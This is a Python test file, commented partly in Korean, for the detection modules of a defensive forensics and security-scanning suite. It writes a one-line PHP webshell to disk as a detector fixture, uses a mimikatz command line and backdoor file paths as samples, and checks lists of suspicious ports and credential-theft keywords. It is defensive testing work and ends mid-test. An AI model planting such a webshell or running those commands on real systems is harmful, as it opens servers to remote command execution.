        p1 = [a for a in AGENCY_CATALOG if a["priority"] == 1]
        assert len(p1) >= 8, f"P1 기관 부족: {len(p1)}"

    def test_cisa_in_catalog(self):
        from global_intel.collectors.intl_agency_collector import AGENCY_CATALOG
        ids = {a["id"] for a in AGENCY_CATALOG}
        assert "cisa_kev" in ids
        assert "nvd_nist" in ids
        assert "kisa_krcert" in ids

    def test_init(self, coll):
        assert coll is not None
        assert os.path.exists(coll.db_path)

    def test_stats_empty(self, coll):
        s = coll.stats()
        assert s["total_items"] == 0
        assert s["catalog_size"] == len(__import__(
            "global_intel.collectors.intl_agency_collector",
            fromlist=["AGENCY_CATALOG"]
        ).AGENCY_CATALOG)

    def test_rss_parser(self, coll):
        rss = """<?xml version="1.0"?><rss version="2.0"><channel>
<item><title>CVE-2024-1234 Critical RCE</title>
<link>https://test.gov/advisory</link>
<description>Remote code execution CVSS 9.8</description>
<pubDate>Mon, 14 Mar 2024 09:00:00 GMT</pubDate></item>
<item><title>HIGH XSS vulnerability</title>
<link>https://test.gov/advisory2</link>
<description>Cross-site scripting</description></item>
</channel></rss>"""
        items = coll._parse_rss(rss)
        assert len(items) == 2
        assert "CVE-2024-1234" in items[0]["title"]

    def test_severity_inference(self, coll):
        assert coll._infer_severity("Critical RCE remote code execution") == "CRITICAL"
        assert coll._infer_severity("High privilege escalation") == "HIGH"
        assert coll._infer_severity("XSS cross-site scripting") in ("MEDIUM","HIGH")

    def test_score_calculation(self, coll):
        s1 = coll._calc_score(9.0, 0.8, True, 2.0)   # KEV + KR
        s2 = coll._calc_score(5.0, 0.0, False, 1.0)   # 보통
        assert s1 > s2
        assert s1 <= 15.0
        assert s2 >= 0

    def test_kev_collection_offline(self, coll):
        """KEV 수집 오프라인 (DB만 초기화)"""
        assert coll.get_kev_by_date(30) == []
        assert coll.get_kr_priority_feed() == []

    def test_search_cve_empty(self, coll):
        results = coll.search_cve("CVE-2021-44228")
        assert isinstance(results, list)


class _TestContinuousUpdater_DISABLED:

    @pytest.fixture
    def updater(self, tmp_path):
        from global_intel.collectors.continuous_updater import ContinuousUpdater
        return ContinuousUpdater(
            base_dir=str(tmp_path),
            db_path=str(tmp_path/"updater.db"),
            schedule={1:300, 2:1800, 3:7200, 4:21600, 5:43200},
        )

    def test_init(self, updater):
        assert updater is not None
        assert not updater._running

    def test_stats_initial(self, updater):
        s = updater.stats()
        assert "is_running" in s
        assert s["is_running"] is False
        assert s["total_runs"] == 0
        assert "schedule" in s

    def test_schedule_format(self, updater):
        s = updater.stats()
        assert "P1" in s["schedule"]
        assert "P2" in s["schedule"]

    def test_default_schedule(self):
        from global_intel.collectors.continuous_updater import ContinuousUpdater
        u = ContinuousUpdater.__new__(ContinuousUpdater)
        assert ContinuousUpdater.DEFAULT_SCHEDULE[1] == 5 * 60
        assert ContinuousUpdater.DEFAULT_SCHEDULE[2] == 30 * 60
        assert ContinuousUpdater.DEFAULT_SCHEDULE[4] == 6 * 60 * 60

    def test_start_stop(self, updater):
        updater._init_db()
        updater._last_run = {}
        updater._lock = __import__("threading").Lock()
        updater.start(daemon=True)
        import time; time.sleep(0.2)
        assert updater._running is True
        updater.stop()
        assert updater._running is False


# ══ VirusTotalScanner 테스트 ══════════════════════════════════════════════════
class TestVirusTotalScanner:

    @pytest.fixture
    def vt(self, tmp_path):
        from forensic.collectors.virustotal_scanner import VirusTotalScanner
        return VirusTotalScanner(
            api_key="",  # 테스트: API 키 없음
            db_path=str(tmp_path/"vt.db"),
            cache_hours=24,
            rate_limit=4,
        )

    def test_init(self, vt):
        assert vt is not None
        assert os.path.exists(vt.db_path)

    def test_stats_no_key(self, vt):
        s = vt.stats()
        assert s["api_configured"] is False
        assert "total_files_checked" in s
        assert "rate_limit" in s

    def test_check_file_no_key(self, vt):
        r = vt.check_file_hash(sha256="a" * 64)
        assert "error" in r

    def test_check_url_no_key(self, vt):
        r = vt.check_url("https://example.com")
        assert "error" in r

    def test_check_ip_no_key(self, vt):
        r = vt.check_ip("8.8.8.8")
        assert "error" in r

    def test_private_ip_excluded(self, vt):
        r = vt.check_ip("192.168.1.1")
        assert r is not None
        assert r.get("severity") == "CLEAN"

    def test_private_ip_detection(self, vt):
        assert vt._is_private_ip("192.168.0.1") is True
        assert vt._is_private_ip("10.0.0.1") is True
        assert vt._is_private_ip("172.16.0.1") is True
        assert vt._is_private_ip("127.0.0.1") is True
        assert vt._is_private_ip("8.8.8.8") is False
        assert vt._is_private_ip("185.220.101.1") is False

    def test_severity_thresholds(self, vt):
        assert vt._stats_to_severity(15) == "CRITICAL"
        assert vt._stats_to_severity(7)  == "HIGH"
        assert vt._stats_to_severity(3)  == "MEDIUM"
        assert vt._stats_to_severity(1)  == "LOW"
        assert vt._stats_to_severity(0)  == "CLEAN"

    def test_sha256_calc(self, vt, tmp_path):
        testfile = tmp_path / "test.bin"
        testfile.write_bytes(b"hello world")
        import hashlib
        expected = hashlib.sha256(b"hello world").hexdigest()
        result = vt._calc_sha256(str(testfile))
        assert result == expected

    def test_sha256_missing_file(self, vt):
        result = vt._calc_sha256("/nonexistent/file.exe")
        assert result is None

    def test_rate_limit_wait(self, vt):
        """Rate limit 대기 로직 크래시 없음"""
        import time
        start = time.time()
        vt._rate_limit_wait()
        vt._rate_limit_wait()
        elapsed = time.time() - start
        assert elapsed >= 0  # 크래시 없음

    def test_cache_and_retrieve(self, vt):
        """파일 결과 캐시 저장 및 조회"""
        dummy = {
            "sha256":       "a" * 64,
            "md5":          "b" * 32,
            "sha1":         "c" * 40,
            "file_name":    "test.exe",
            "file_path":    "/tmp/test.exe",
            "file_size":    1024,
            "detected_by":  5,
            "total_engines": 70,
            "severity":     "HIGH",
            "malware_names": ["Trojan.Generic"],
            "trusted_engines": {"Microsoft":"Trojan.Generic"},
            "vt_link":      "https://www.virustotal.com/gui/file/aaa",
            "scan_date":    "2026-03-14",
        }
        vt._cache_file_result(dummy)
        cached = vt._get_cached_file("a" * 64)
        assert cached is not None
        assert cached["severity"] == "HIGH"
        assert cached["detected_by"] == 5
        assert "from_cache" in cached

    def test_cache_expiry(self, vt, tmp_path):
        """캐시 만료 테스트"""
        from forensic.collectors.virustotal_scanner import VirusTotalScanner
        vt_short = VirusTotalScanner(
            api_key="", db_path=str(tmp_path/"vt_short.db"),
            cache_hours=0  # 즉시 만료
        )
        dummy = {
            "sha256": "d" * 64, "md5": "", "sha1": "",
            "file_name": "x.exe", "file_path": "", "file_size": 0,
            "detected_by": 1, "total_engines": 70,
            "severity": "LOW", "malware_names": [],
            "trusted_engines": {}, "vt_link": "", "scan_date": "",
        }
        vt_short._cache_file_result(dummy)
        import time; time.sleep(0.01)
        cached = vt_short._get_cached_file("d" * 64)
        # 캐시 만료 시 None
        assert cached is None

    def test_get_running_processes_no_crash(self, vt):
        """프로세스 목록 조회 크래시 없음"""
        procs = vt._get_running_processes()
        assert isinstance(procs, list)

    def test_malicious_files_empty(self, vt):
        results = vt.get_malicious_files()
        assert isinstance(results, list)

    def test_process_scan_results_empty(self, vt):
        results = vt.get_process_scan_results()
        assert isinstance(results, list)

    def test_scan_forensic_files_no_crash(self, vt, tmp_path):
        """포렌식 파일 스캔 크래시 없음 (API 키 없음)"""
        results = vt.scan_forensic_files(forensic_dir=str(tmp_path))
        # API 키 없으므로 빈 결과
        assert isinstance(results, list)

    def test_run_full_scan_no_key(self, vt, tmp_path):
        """전체 스캔 크래시 없음 (API 키 없음)"""
        result = vt.run_full_scan(
            forensic_dir=str(tmp_path),
            scan_processes=False,
            scan_forensic=False,
            scan_downloads=False,
        )
        assert "error" in result or "summary" in result

    def test_malicious_thresholds(self):
        from forensic.collectors.virustotal_scanner import MALICIOUS_THRESHOLDS
        assert MALICIOUS_THRESHOLDS["CRITICAL"] >= 10
        assert MALICIOUS_THRESHOLDS["HIGH"] >= 5
        assert MALICIOUS_THRESHOLDS["CLEAN"] == 0

    def test_trusted_engines_set(self):
        from forensic.collectors.virustotal_scanner import TRUSTED_ENGINES
        assert "AhnLab-V3" in TRUSTED_ENGINES  # 한국 엔진
        assert "ALYac" in TRUSTED_ENGINES        # 한국 엔진
        assert "Microsoft" in TRUSTED_ENGINES
        assert "Kaspersky" in TRUSTED_ENGINES
        assert len(TRUSTED_ENGINES) >= 15

    def test_html_report_generated(self, vt, tmp_path):
        """HTML 보고서 생성 테스트"""
        from forensic.collectors.virustotal_scanner import generate_vt_html_report
        scan_result = {
            "processes": [],
            "forensic_files": [],
            "browser_downloads": [],
            "summary": {"total_scanned":0,"malicious":0,"suspicious":0,"clean":0},
        }
        out = str(tmp_path / "vt_report.html")
        path = generate_vt_html_report(vt, scan_result, out)
        assert os.path.exists(path)
        content = open(path, encoding="utf-8").read()
        assert "VirusTotal" in content
        assert "NextSAST v7.1" in content
        assert "AhnLab" in content  # 한국 엔진 언급


class TestAgent17:

    def test_init(self, tmp_path):
        from agent_ext.agent17_virustotal import Agent17VirusTotalGuard
        a = Agent17VirusTotalGuard(api_key="", forensic_dir=str(tmp_path))
        assert a.AGENT_ID == "agent-17"
        assert a.AGENT_NAME == "VirusTotal Guard"
        assert a.vt is not None

    def test_run_no_key(self, tmp_path):
        from agent_ext.agent17_virustotal import Agent17VirusTotalGuard
        a = Agent17VirusTotalGuard(api_key="", forensic_dir=str(tmp_path))
        result = a.run({"scan_processes": False,
                        "scan_forensic": False,
                        "scan_downloads": False})
        assert "agent_id" in result or "error" in result

    def test_cross_verify_empty(self, tmp_path):
        from agent_ext.agent17_virustotal import Agent17VirusTotalGuard
        a = Agent17VirusTotalGuard(api_key="", forensic_dir=str(tmp_path))
        result = a._cross_verify({"processes":[],"forensic_files":[]}, [])
        assert result == []


# ══ SysmonCollector 테스트 ════════════════════════════════════════════════════
class TestSysmonCollector:

    @pytest.fixture
    def col(self, tmp_path):
        from forensic.collectors.sysmon_collector import SysmonCollector
        return SysmonCollector(db_path=str(tmp_path/"sysmon.db"))

    def test_init(self, col):
        assert col is not None
        import platform
        assert col._platform == platform.system().lower()

    def test_stats_empty(self, col):
        s = col.stats()
        assert "platform" in s
        assert "total_processes" in s
        assert "suspicious_connections" in s

    def test_autorun_locations(self):
        from forensic.collectors.sysmon_collector import AUTORUN_LOCATIONS
        assert "windows" in AUTORUN_LOCATIONS
        assert "linux" in AUTORUN_LOCATIONS
        assert "darwin" in AUTORUN_LOCATIONS
        # Linux 최소 10개 위치
        assert len(AUTORUN_LOCATIONS["linux"]) >= 10
        assert len(AUTORUN_LOCATIONS["darwin"]) >= 7
        assert len(AUTORUN_LOCATIONS["windows"]) >= 8

    def test_suspicious_patterns(self):
        from forensic.collectors.sysmon_collector import SUSPICIOUS_PATTERNS
        assert "proc_name" in SUSPICIOUS_PATTERNS
        assert "cmdline" in SUSPICIOUS_PATTERNS
        assert "autorun_path" in SUSPICIOUS_PATTERNS
        assert "suspicious_port" in SUSPICIOUS_PATTERNS
        # 알려진 악성 포트 포함
        assert 4444 in SUSPICIOUS_PATTERNS["suspicious_port"]  # Metasploit
        assert 31337 in SUSPICIOUS_PATTERNS["suspicious_port"]  # 전통 백도어

    def test_snapshot_processes(self, col):
        """프로세스 스냅샷 크래시 없음"""
        procs = col.snapshot_processes(check_vt=False)
        assert isinstance(procs, list)
        assert len(procs) >= 0

    def test_snapshot_network(self, col):
        """네트워크 스냅샷 크래시 없음"""
        nets = col.snapshot_network()
        assert isinstance(nets, list)

    def test_scan_autoruns(self, col):
        """자동 시작 스캔 크래시 없음"""
        runs = col.scan_autoruns()
        assert isinstance(runs, list)
        # 각 항목에 필수 필드
        for r in runs:
            assert "location" in r
            assert "name" in r or "command" in r

    def test_audit_permissions(self, col, tmp_path):
        """권한 감사 — 테스트 파일로"""
        # 테스트 파일 생성
        testfile = tmp_path / "test.sh"
        testfile.write_text("#!/bin/bash\necho hello")
        testfile.chmod(0o755)
        perms = col.audit_permissions([str(testfile)])
        assert len(perms) == 1
        assert "perm_octal" in perms[0]
        assert "owner" in perms[0]

    def test_analyze_process_clean(self, col):
        """정상 프로세스 분석"""
        proc = {"name":"nginx","exe":"/usr/sbin/nginx","cmdline":"nginx -g daemon off","user":"www-data"}
        findings = col._analyze_process(proc)
        assert isinstance(findings, list)

    def test_analyze_process_malicious(self, col):
        """악성 프로세스명 탐지"""
        proc = {"name":"mimikatz.exe","exe":"/tmp/mimikatz.exe","cmdline":"mimikatz privilege::debug","user":"Administrator"}
        findings = col._analyze_process(proc)
        assert len(findings) > 0
        assert any("mimikatz" in f.get("msg","").lower() for f in findings)

    def test_analyze_process_tmp_exec(self, col):
        """/tmp 실행 파일 탐지"""
        proc = {"name":"payload","exe":"/tmp/payload.sh","cmdline":"/tmp/payload.sh","user":"root"}
        findings = col._analyze_process(proc)
        assert any(f.get("type")=="tmp_exec" for f in findings)

    def test_analyze_connection_clean(self, col):
        """정상 연결"""
        conn = {"proto":"TCP","remote_addr":"8.8.8.8","remote_port":443,"local_port":58000,"state":"ESTABLISHED"}
        # 정상 외부 HTTPS 연결은 의심 아님
        assert col._analyze_connection(conn) is False

    def test_analyze_connection_meterpreter(self, col):
        """Metasploit 포트 탐지"""
        conn = {"proto":"TCP","remote_addr":"1.2.3.4","remote_port":4444,"local_port":55000}
        assert col._analyze_connection(conn) is True

    def test_analyze_connection_tor(self, col):
        """Tor 포트 탐지"""
        conn = {"proto":"TCP","remote_addr":"1.2.3.4","remote_port":9050,"local_port":55001}
        assert col._analyze_connection(conn) is True

    def test_calc_entropy(self, col, tmp_path):
        """엔트로피 계산"""
        # 반복 데이터 = 낮은 엔트로피
        low_ent = tmp_path / "low.bin"
        low_ent.write_bytes(b"A" * 1024)
        e1 = col._calc_entropy(str(low_ent))
        assert 0 <= e1 < 1.0

        # 랜덤 데이터 = 높은 엔트로피
        import os
        high_ent = tmp_path / "high.bin"
        high_ent.write_bytes(os.urandom(1024))
        e2 = col._calc_entropy(str(high_ent))
        assert e2 > 5.0

    def test_check_signatures(self, col, tmp_path):
        """파일 서명 검증 크래시 없음"""
        testfile = tmp_path / "test.exe"
        testfile.write_bytes(b"\x7fELF" + b"\x00" * 100)
        results = col.check_signatures([str(testfile)])
        assert isinstance(results, list)

    def test_findings_to_severity(self, col):
        assert col._findings_to_severity([]) == "CLEAN"
        assert col._findings_to_severity([{"sev":"HIGH"}]) == "HIGH"
        assert col._findings_to_severity([{"sev":"MEDIUM"},{"sev":"CRITICAL"}]) == "CRITICAL"

    def test_calc_hash(self, col, tmp_path):
        import hashlib
        testfile = tmp_path / "hash.txt"
        testfile.write_bytes(b"hello world")
        sha256 = col._calc_hash(str(testfile), "sha256")
        assert sha256 == hashlib.sha256(b"hello world").hexdigest()

    def test_run_full_analysis_no_crash(self, col):
        """전체 분석 크래시 없음"""
        result = col.run_full_analysis(
            check_vt=False, scan_processes=True, scan_network=False,
            scan_autoruns=True, scan_permissions=False,
        )
        assert "platform" in result
        assert "summary" in result
        assert "processes" in result

    def test_list_open_handles_no_crash(self, col):
        """핸들 목록 크래시 없음"""
        handles = col.list_open_handles(max_results=10)
        assert isinstance(handles, list)


class TestAgent18SysmonGuard:

    def test_init(self, tmp_path):
        from agent_ext.agent18_sysmon_guard import Agent18SysmonGuard
        a = Agent18SysmonGuard(forensic_dir=str(tmp_path))
        assert a.AGENT_ID == "agent-18"
        assert a.sysmon is not None

    def test_run_minimal(self, tmp_path):
        from agent_ext.agent18_sysmon_guard import Agent18SysmonGuard
        a = Agent18SysmonGuard(forensic_dir=str(tmp_path))
        result = a.run({
            "scan_processes": True, "scan_network": False,
            "scan_autoruns": False, "scan_permissions": False,
            "scan_signatures": False, "scan_handles": False,
            "check_vt": False,
        })
        assert result.get("agent_id") == "agent-18"
        assert "analysis" in result or "error" in result

    def test_html_report(self, tmp_path):
        from agent_ext.agent18_sysmon_guard import generate_sysmon_html
        analysis = {
            "platform": "linux",
            "processes": [], "network": [], "autoruns": [],
            "permissions": [],
            "summary": {"critical":0,"high":0,"total_processes":5,
                        "total_connections":3,"total_autoruns":8,
                        "suspicious_connections":0},
        }
        out = str(tmp_path / "sysmon.html")
        path = generate_sysmon_html(analysis, out)
        assert os.path.exists(path)
        content = open(path, encoding="utf-8").read()
        assert "SysmonGuard" in content
        assert "Sysinternals" in content
        assert "NextSAST v7.1" in content


# ══ MemoryAnalyzer + RootkitDetector + FileWatcher 테스트 ═════════════════════
class TestMemoryAnalyzer:

    @pytest.fixture
    def ma(self, tmp_path):
        from forensic.collectors.memory_analyzer import MemoryAnalyzer
        return MemoryAnalyzer(db_path=str(tmp_path/"mem.db"))

    def test_init(self, ma):
        assert ma is not None
        assert os.path.exists(ma.db_path)

    def test_stats_empty(self, ma):
        s = ma.stats()
        assert "platform" in s
        assert "procs_analyzed" in s

    def test_get_memory_overview(self, ma):
        r = ma.get_memory_overview()
        assert "total_mb" in r or "error" in r
        if "total_mb" in r:
            assert r["total_mb"] >= 0

    def test_analyze_process_memory_self(self, ma):
        """자기 자신 프로세스 분석"""
        import os
        r = ma.analyze_process_memory(os.getpid())
        assert "pid" in r
        assert "regions" in r or "error" in r

    def test_get_all_pids(self, ma):
        pids = ma._get_all_pids()
        assert isinstance(pids, list)
        assert len(pids) > 0

    def test_parse_size_kb(self, ma):
        assert ma._parse_size_kb("4K") == 4
        assert ma._parse_size_kb("2M") == 2048
        assert ma._parse_size_kb("1G") == 1048576
        assert ma._parse_size_kb("100") == 100


class TestRootkitDetector:

    @pytest.fixture
    def rd(self, tmp_path):
        from forensic.collectors.rootkit_detector import RootkitDetector
        return RootkitDetector(db_path=str(tmp_path/"rootkit.db"))

    def test_init(self, rd):
        assert rd is not None

    def test_stats_empty(self, rd):
        s = rd.stats()
        assert "total_scans" in s
        assert "critical" in s

    def test_check_ld_preload_clean(self, rd):
        """정상 환경에서 ld.so.preload 없음"""
        import platform
        if platform.system().lower() != "linux":
            return
        findings = rd._check_ld_preload()
        # 테스트 환경에선 보통 없음
        assert isinstance(findings, list)

    def test_check_env_preload(self, rd):
        """환경변수 LD_PRELOAD 체크"""
        import os, platform
        if platform.system().lower() != "linux":
            return
        findings = rd._check_env_preload()
        assert isinstance(findings, list)

    def test_check_ssh_backdoor_structure(self, rd):
        """SSH 백도어 체크 크래시 없음"""
        findings = rd._check_ssh_backdoor()
        assert isinstance(findings, list)

    def test_check_sniffer_clean(self, rd):
        """스니퍼 탐지 크래시 없음"""
        findings = rd._check_sniffer()
        assert isinstance(findings, list)

    def test_known_rootkit_paths(self):
        from forensic.collectors.rootkit_detector import KNOWN_ROOTKIT_PATHS
        assert len(KNOWN_ROOTKIT_PATHS) >= 5
        import re
        for pat in KNOWN_ROOTKIT_PATHS:
            assert re.compile(pat)  # 유효한 정규식

    def test_scan_no_crash(self, rd):
        """전체 스캔 크래시 없음"""
        r = rd.scan()
        assert "scan_time" in r
        assert "checks_run" in r
        assert "findings" in r
        assert isinstance(r["findings"], list)


class TestFileWatcher:

    @pytest.fixture
    def fw(self, tmp_path):
        from forensic.collectors.file_watcher import FileWatcher
        return FileWatcher(db_path=str(tmp_path/"events.db"))

    def test_init(self, fw):
        assert fw is not None
        assert not fw._running

    def test_stats_empty(self, fw):
        s = fw.stats()
        assert "total_events" in s
        assert "is_running" in s
        assert s["is_running"] is False

    def test_webshell_detection(self, fw, tmp_path):
        """웹셸 패턴 탐지"""
        webshell = tmp_path / "shell.php"
        webshell.write_text("<?php system($_GET['cmd']); ?>")
        assert fw._check_webshell(str(webshell)) is True

    def test_clean_php(self, fw, tmp_path):
        """정상 PHP는 웹셸 아님"""
        clean = tmp_path / "index.php"
        clean.write_text("<?php echo 'Hello World'; ?>")
        assert fw._check_webshell(str(clean)) is False

    def test_watch_targets_defined(self):
        from forensic.collectors.file_watcher import WATCH_TARGETS
        assert "linux" in WATCH_TARGETS
        assert "darwin" in WATCH_TARGETS
        assert "windows" in WATCH_TARGETS
        # Linux 최소 경로 수
        assert len(WATCH_TARGETS["linux"]) >= 10

    def test_audit_snapshot(self, fw):
        """스냅샷 감사 크래시 없음"""
        r = fw.audit_snapshot()
        assert "snap_time" in r
        assert "findings" in r
        assert isinstance(r["findings"], list)

    def test_handle_event_tmp_exec(self, fw, tmp_path):
        """임시 디렉토리 실행 파일 이벤트 처리"""
        fw._handle_event("created", "/tmp/backdoor.sh", "임시 파일")
        events = fw.get_recent_events(hours=1, severity="CRITICAL")
        assert len(events) >= 1
        assert any("backdoor.sh" in e["path"] for e in events)

    def test_suspicious_extensions(self):
        from forensic.collectors.file_watcher import SUSPICIOUS_EXTENSIONS
        assert ".exe" in SUSPICIOUS_EXTENSIONS
        assert ".sh" in SUSPICIOUS_EXTENSIONS
        assert ".php" in SUSPICIOUS_EXTENSIONS
        assert ".ps1" in SUSPICIOUS_EXTENSIONS

    def test_get_recent_events_empty(self, fw):
        events = fw.get_recent_events(hours=1)
        assert isinstance(events, list)

    def test_start_stop(self, fw):
        """start/stop 크래시 없음"""
        result = fw.start(priority_max=1)
        assert isinstance(result, bool)
        fw.stop()
        assert fw._running is False


# ══ SigmaEngine 테스트 ════════════════════════════════════════════════════════
class TestSigmaEngine:

    @pytest.fixture
    def eng(self, tmp_path):
        from forensic.analyzers.sigma_engine import SigmaEngine
        return SigmaEngine(
            db_path=str(tmp_path/"sigma.db"),
            base_dir=str(tmp_path),
        )

    def test_builtin_rules_count(self):
        from forensic.analyzers.sigma_engine import BUILTIN_SIGMA_RULES
        assert len(BUILTIN_SIGMA_RULES) >= 25

    def test_kr_rules_present(self):
        from forensic.analyzers.sigma_engine import BUILTIN_SIGMA_RULES
        kr_rules = [r for r in BUILTIN_SIGMA_RULES
                    if any("korea" in t or "kimsuky" in t or "lazarus" in t
                           for t in r.get("tags",[]))]
        assert len(kr_rules) >= 3

    def test_all_rules_have_required_fields(self):
        from forensic.analyzers.sigma_engine import BUILTIN_SIGMA_RULES
        for r in BUILTIN_SIGMA_RULES:
            assert "id" in r, f"id 없음: {r}"
            assert "title" in r
            assert "severity" in r
            assert "detection" in r

    def test_tactics_covered(self):
        from forensic.analyzers.sigma_engine import BUILTIN_SIGMA_RULES
        tactics = {r.get("tactic","") for r in BUILTIN_SIGMA_RULES}
        required = {"Initial Access","Execution","Persistence",
                    "Credential Access","Defense Evasion","Exfiltration","Impact"}
        for t in required:
            assert t in tactics, f"전술 누락: {t}"

    def test_stats_empty(self, eng):
        s = eng.stats()
        assert "builtin_rules" in s
        assert s["builtin_rules"] >= 25
        assert "kr_rules" in s

    def test_list_rules(self, eng):
        rules = eng.list_rules()
        assert len(rules) >= 25
        for r in rules:
            assert "id" in r and "title" in r

    def test_add_custom_rule(self, eng):
        rule = {
            "id":        "custom-001",
            "title":     "테스트 커스텀 규칙",
            "severity":  "high",
            "tactic":    "Execution",
            "detection": {"keywords": [r"test_pattern_xyz"]},
        }
        result = eng.add_custom_rule(rule)
        assert result["ok"] is True
        assert len(eng._custom_rules) == 1

    def test_add_invalid_custom_rule(self, eng):
        result = eng.add_custom_rule({"title": "incomplete"})
        assert result["ok"] is False

    def test_run_all_rules_no_data(self, eng):
        """데이터 없을 때 크래시 없음"""
        r = eng.run_all_rules(hours=1)
        assert "rules_applied" in r
        assert "total_hits" in r
        assert isinstance(r.get("hits",[]), list)

    def test_correlate_chains_empty(self, eng):
        chains = eng._correlate_chains([])
        assert isinstance(chains, list)

    def test_correlate_chains_ransomware(self, eng):
        """랜섬웨어 체인 탐지"""
        hits = [
            {"tactic":"Initial Access",  "rule_id":"sigma-001"},
            {"tactic":"Defense Evasion", "rule_id":"sigma-040"},
            {"tactic":"Impact",          "rule_id":"sigma-100"},
        ]
        chains = eng._correlate_chains(hits)
        assert any("랜섬웨어" in c.get("attack_name","") for c in chains)

    def test_apply_rule_match(self, eng):
        """규칙 패턴 매칭"""
        rule = {
            "id": "test-001", "title": "테스트",
            "severity": "critical", "tactic": "Execution",
            "detection": {"keywords": [r"mimikatz", r"sekurlsa"]},
        }
        data = {"test": [{"content": "running mimikatz.exe on host"}]}
        hits = eng._apply_rule(rule, data)
        assert len(hits) > 0
        assert hits[0]["rule_id"] == "test-001"

    def test_apply_rule_no_match(self, eng):
        rule = {
            "id": "test-002", "title": "테스트2",
            "severity": "high", "tactic": "Persistence",
            "detection": {"keywords": [r"very_rare_string_xyz_123"]},
        }
        data = {"test": [{"content": "normal log entry"}]}
        hits = eng._apply_rule(rule, data)
        assert hits == []

    def test_recent_hits_empty(self, eng):
        hits = eng.get_recent_hits(hours=1)
        assert isinstance(hits, list)


# ══ SysmonXmlParser 테스트 ════════════════════════════════════════════════════
class TestSysmonXmlParser:

    @pytest.fixture
    def parser(self, tmp_path):
        from forensic.parsers.sysmon_xml_parser import SysmonXmlParser
        return SysmonXmlParser(db_path=str(tmp_path/"sysmon_events.db"))

    def test_init(self, parser):
        assert parser is not None

    def test_stats_empty(self, parser):
        s = parser.stats()
        assert "total_events" in s
        assert "supported_event_ids" in s
        assert s["supported_event_ids"] >= 24

    def test_high_risk_events(self):
        from forensic.parsers.sysmon_xml_parser import HIGH_RISK_EVENTS
        assert 8  in HIGH_RISK_EVENTS   # CreateRemoteThread
        assert 10 in HIGH_RISK_EVENTS   # ProcessAccess
        assert 25 in HIGH_RISK_EVENTS   # ProcessTampering
        assert len(HIGH_RISK_EVENTS) >= 5

    def test_event_map_complete(self):
        from forensic.parsers.sysmon_xml_parser import SYSMON_EVENT_MAP
        assert len(SYSMON_EVENT_MAP) >= 24
        # 필수 이벤트
        assert 1 in SYSMON_EVENT_MAP   # ProcessCreate
        assert 3 in SYSMON_EVENT_MAP   # NetworkConnect
        assert 8 in SYSMON_EVENT_MAP   # CreateRemoteThread
        assert 22 in SYSMON_EVENT_MAP  # DnsQuery

    def test_parse_event_from_xml(self, parser):
        """가상 Sysmon XML 이벤트 파싱"""
        xml_str = """<Event>
<System>
  <EventID>1</EventID>
  <TimeCreated>2026-03-14T09:00:00.000Z</TimeCreated>
  <Computer>WORKSTATION-01</Computer>
</System>
<EventData>
  <Data Name="UtcTime">2026-03-14 09:00:00.000</Data>
  <Data Name="ProcessId">1234</Data>
  <Data Name="Image">C:\\Windows\\System32\\cmd.exe</Data>
  <Data Name="CommandLine">cmd.exe /c whoami</Data>
</EventData>
</Event>"""
        import xml.etree.ElementTree as ET
        elem  = ET.fromstring(xml_str)
        event = parser._parse_event(elem)
        # Event ID 1은 INFO라서 None 반환 (High Risk 아님)
        # 파싱 자체는 크래시 없음

    def test_parse_event_remote_thread(self, parser):
        """CreateRemoteThread 이벤트 파싱"""
        xml_str = """<Event>
<System>
  <EventID>8</EventID>
  <TimeCreated>2026-03-14T09:00:00Z</TimeCreated>
  <Computer>TEST-PC</Computer>
</System>
<EventData>
  <Data Name="SourceImage">C:\\malware\\inject.exe</Data>
  <Data Name="TargetImage">C:\\Windows\\System32\\lsass.exe</Data>
  <Data Name="ProcessId">666</Data>
</EventData>
</Event>"""
        import xml.etree.ElementTree as ET
        elem  = ET.fromstring(xml_str)
        event = parser._parse_event(elem)
        assert event is not None
        assert event["event_id"] == 8
        assert event["severity"] == "CRITICAL"

    def test_analyze_severity_event_8(self, parser):
        sev, finding = parser._analyze_severity(8,"","","",0,"")
        assert sev == "CRITICAL"

    def test_analyze_severity_event_10_lsass(self, parser):
        sev, finding = parser._analyze_severity(10,"attacker.exe","","",0,"lsass.exe")
        assert sev == "CRITICAL"
        assert "LSASS" in finding

    def test_analyze_severity_suspicious_port(self, parser):
        sev, _ = parser._analyze_severity(3,"test.exe","","1.2.3.4",4444,"")
        assert sev == "CRITICAL"

    def test_parse_file_missing(self, parser):
        r = parser.parse_file("/nonexistent/sysmon.xml")
        assert "error" in r

    def test_get_critical_events_empty(self, parser):
        events = parser.get_critical_events(hours=24)
        assert isinstance(events, list)

    def test_suspicious_patterns_valid_regex(self):
        from forensic.parsers.sysmon_xml_parser import SUSPICIOUS_SYSMON_PATTERNS
        import re
        for cat, patterns in SUSPICIOUS_SYSMON_PATTERNS.items():
            for pat, sev, desc in patterns:
                assert re.compile(pat), f"유효하지 않은 패턴: {pat}"


# ══ OsqueryAdapter 테스트 ═════════════════════════════════════════════════════
class TestOsqueryAdapter:

    @pytest.fixture
    def adapter(self, tmp_path):
        from forensic.collectors.osquery_adapter import OsqueryAdapter
        return OsqueryAdapter(
            db_path=str(tmp_path/"osquery.db"),
            osquery_bin="/nonexistent/osqueryi",  # 테스트: 미설치
        )

    def test_init(self, adapter):
        assert adapter is not None

    def test_not_available(self, adapter):
        assert adapter.is_available() is False

    def test_run_query_not_available(self, adapter):
        r = adapter.run_query("SELECT 1")
        assert "error" in r or r.get("available") is False

    def test_run_security_queries_not_available(self, adapter):
        r = adapter.run_security_queries()
        assert r.get("available") is False
        assert "install" in r

    def test_stats(self, adapter):
        s = adapter.stats()
        assert "available" in s
        assert "security_queries" in s
        assert s["security_queries"] >= 8

    def test_security_queries_defined(self):
        from forensic.collectors.osquery_adapter import SECURITY_QUERIES
        required = ["suspicious_processes","listening_ports","startup_items",
                    "suid_files","kernel_modules"]
        for key in required:
            assert key in SECURITY_QUERIES, f"쿼리 없음: {key}"
            assert "sql" in SECURITY_QUERIES[key]
            assert "desc" in SECURITY_QUERIES[key]


# ══ PatchSnippetGenerator 테스트 ═════════════════════════════════════════════
class TestPatchSnippetGenerator:

    @pytest.fixture
    def gen(self):
        from scanner.patch_snippet_generator import PatchSnippetGenerator
        return PatchSnippetGenerator()

    def test_stats(self, gen):
        s = gen.stats()
        assert "total_snippets" in s
        assert s["total_snippets"] >= 7
        assert "by_language" in s
        assert "python" in s["by_language"]

    def test_list_supported_rules(self, gen):
        rules = gen.list_supported_rules()
        assert len(rules) >= 7
        assert "ULTRA-SQLI-001" in rules
        assert "ULTRA-HARDCODE-001" in rules

    def test_get_snippet_sqli(self, gen):
